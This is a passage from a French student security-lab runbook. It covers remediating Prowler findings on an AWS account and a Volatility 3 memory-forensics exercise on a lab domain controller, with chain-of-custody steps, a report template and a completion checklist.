|---|---|
| Blocage de l'accès public S3 au niveau du compte absent | `aws s3control put-public-access-block --account-id $ACC --public-access-block-configuration BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true` |
| Chiffrement EBS par défaut désactivé | `aws ec2 enable-ebs-encryption-by-default --region $R` |
| Politique de mots de passe IAM faible | fait en C9 |
| Clé d'accès de plus de 90 jours | rotation de la clé `svc-backup` |
| CloudTrail sans validation / non multi-régions | fait en P6-S3 |
| Security Group par défaut avec règles | fait en P6-S2 |

Les constats non corrigeables (ex. service payant) sont **justifiés** dans le rapport (risque accepté). Relancer vers `~/prowler-apres` : **objectif 0 CRITICAL / 0 HIGH**.

> [!example] 📸 CAPTURE `P6-C2-01` / `P6-C2-02` (preuves exigées)
> **Quoi :** synthèse des rapports initial et final (nombre de constats par sévérité).
> **Fichier :** `evidence/P6/P6-C2-0<1|2>_cloudshell_AAAAMMJJ_anouar.png` + rapports HTML dans `cloud/prowler/`

> [!success] 💾 COMMIT
> **Message :** `test(p6-c2): prowler avant (X critical/Y high) et apres (0/0)`

---

## C12 — Analyse forensique avec Volatility 3 (P4-C1) — **en dernier**

> [!info] Pourquoi à la fin ?
> Le dump mémoire est pris sur l'infrastructure **finale** : il contient les services, comptes et connexions de toutes les parties, ce qui rend l'analyse plus riche, et il prépare directement le bonus B.

| | |
|---|---|
| **Responsable** | Anouar · **Relecteur** : Soufiane |
| **Dump** | fourni par l'enseignant (question n°6 du [Registre-ecarts](../99-Annexes/Registre-ecarts.md)) ; à défaut, généré sur `atl-dc` |

### 1. Planter un artefact identifiable (si le dump est généré par le groupe)

```powershell
# [atl-dc] en tant que adm.soufiane.{{nom}}
New-Item -ItemType Directory C:\Temp -Force | Out-Null
Set-Content C:\Temp\ZALS-{{GRPnn}}-artefact.txt "Artefact forensique ZALS {{GRPnn}} - $(Get-Date -f o)"
Start-Process notepad.exe C:\Temp\ZALS-{{GRPnn}}-artefact.txt
Start-Process powershell.exe -ArgumentList '-NoProfile -Command "$flag=''ZALS-FLAG-{{GRPnn}}''; Start-Sleep 3600"'
Get-Process notepad, powershell | Select-Object Id, ProcessName, StartTime
```

### 2. Générer le dump (Soufiane, PC hôte)

1. VMware : `atl-dc → VM → Snapshot → Take Snapshot`, nom `AAAAMMJJ-J7-forensique`, **avec** « Snapshot the virtual machine's memory » (exception prévue par la politique de snapshots).
2. Dans le dossier de la VM : récupérer `*.vmem` **et** `*.vmsn` (métadonnées nécessaires à Volatility) du snapshot.
3. Calculer l'empreinte : `Get-FileHash .\*.vmem -Algorithm SHA256` → noter dans la chaîne de preuve.
4. **Ne jamais restaurer** ce snapshot (DC : risque USN rollback) ; le supprimer après l'analyse.
5. Transfert vers le PC d'Anouar par disque USB chiffré (le dump contient des secrets réels de la VM).

### 3. Analyse (PC d'Anouar)

```bash
# [PC Anouar] — environnement Python isolé
python3 -m venv ~/vol3 && ~/vol3/bin/pip install volatility3
cd /chemin/dump && sha256sum atl-dc*.vmem            # doit correspondre à l'empreinte notée
V=~/vol3/bin/vol
$V -f atl-dc-{{GRPnn}}-Snapshot1.vmem windows.info                              # version de Windows, heure du dump
$V -f atl-dc-{{GRPnn}}-Snapshot1.vmem windows.pslist  | tee pslist.txt          # liste des processus (preuve exigée)
$V -f atl-dc-{{GRPnn}}-Snapshot1.vmem windows.pstree  | tee pstree.txt
$V -f atl-dc-{{GRPnn}}-Snapshot1.vmem windows.cmdline | tee cmdline.txt
grep -i "ZALS" cmdline.txt                                                      # artefact : notepad + powershell avec ZALS-FLAG
$V -f atl-dc-{{GRPnn}}-Snapshot1.vmem windows.netscan | tee netscan.txt        # connexions (ex. 10.100.0.4:3389, 1514 vers le SIEM)
$V -f atl-dc-{{GRPnn}}-Snapshot1.vmem windows.filescan | grep -i "ZALS-{{GRPnn}}-artefact"
```

> [!note] Symboles Windows
> Volatility 3 télécharge automatiquement les symboles (PDB) de Microsoft au premier lancement : le PC d'analyse doit avoir Internet. ⚠ Si l'analyse échoue avec « Unsatisfied requirement », vérifier la présence du `.vmsn` à côté du `.vmem` et relancer avec `-vvv`.

### 4. Rapport d'analyse (`virtualization/forensics/rapport-volatility.md`)

| Rubrique | Contenu |
|---|---|
| Contexte | VM, date, méthode d'acquisition, empreinte SHA-256, chaîne de garde |
| Outils | Volatility 3 (version), plugins utilisés |
| Commandes et résultats | une sous-section par plugin, extrait de sortie |
| Artefact retrouvé | PID, nom, ligne de commande contenant `ZALS-FLAG-{{GRPnn}}`, fichier ouvert |
| Interprétation | ce que révèle chaque résultat (processus légitimes, processus suspect, connexions) |
| Limites | ce qu'un dump ne montre pas ; sensibilité du fichier (secrets en mémoire) |
| Destruction | date de suppression sécurisée du dump et du snapshot |

> [!example] 📸 CAPTURE `P4-C1-01` à `P4-C1-03` (preuves exigées)
> **Quoi :** `windows.info`, `windows.pslist` (extrait), `windows.cmdline` montrant l'artefact.
> **Fichier :** `evidence/P4/P4-C1-0<n>_PC-ANOUAR_AAAAMMJJ_anouar.png`

> [!success] 💾 COMMIT
> **Branche :** `test/anouar/p4-c1-volatility` · **Fichiers :** `virtualization/forensics/rapport-volatility.md`, sorties `.txt` (tronquées si elles contiennent des secrets), captures · **Message :** `test(p4-c1): analyse Volatility 3 du DC, processus et artefact retrouves`
> **Interdit :** le dump (`.vmem`, `.vmsn`) — bloqué par `.gitignore`.

---

## ✅ Checklist de sortie des challenges

- [ ] C1 alerte de corrélation · [ ] C2 politiques reliées · [ ] C3 blocage AppArmor · [ ] C4 tableau CIS
- [ ] C5 masquage · [ ] C6 exercice LUKS · [ ] C7 Kerberoasting avant/après · [ ] C8 BloodHound avant/après
- [ ] C9 IAM · [ ] C10 secrets · [ ] C11 Prowler 0/0 · [ ] C12 Volatility

Signature du relecteur : ______________ Date : ______
